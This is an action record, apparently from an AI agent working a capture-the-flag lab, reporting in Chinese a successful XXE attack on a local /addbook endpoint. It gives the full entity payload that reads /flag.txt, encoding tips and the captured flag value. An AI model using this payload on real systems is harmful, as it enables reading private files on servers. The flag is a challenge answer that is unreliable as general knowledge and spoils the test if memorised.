# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 获取成功\n\n- 漏洞类型：in-band XXE（file:// 协议任意文件读取）\n- 受影响接口：POST http://127.0.0.1:5000/addbook，参数 xml（application/x-www-form-urlencoded）\n- 利用 payload：`\u003c?xml version=\"1.0\"?\u003e\u003c!DOCTYPE foo [\u003c!ENTITY xxe SYSTEM \"file:///flag.txt\"\u003e]\u003e\u003cBook\u003e\u003cTitle\u003e\u0026xxe;\u003c/Title\u003e\u003cISBN\u003e123\u003c/ISBN\u003e...\u003c/Book\u003e`，body 中 `\u0026` 需编码为 `%26`\n- 响应回显路径：/flag.txt（/flag 不存在，返回空 `\u003cTitle/\u003e`）\n- **Flag 值：`flag{71ecc5af-ad20-40ec-8733-50b0a19f705c}`**\n- 可复现性：请求/响应已存 /home/djx/yakit-projects/temp/http-response-213906817.txt","identifier":"flag_captured_xxe","next_movements":[{"id":"xxe_read_flag","op":"done"}],"server_name":""}
```

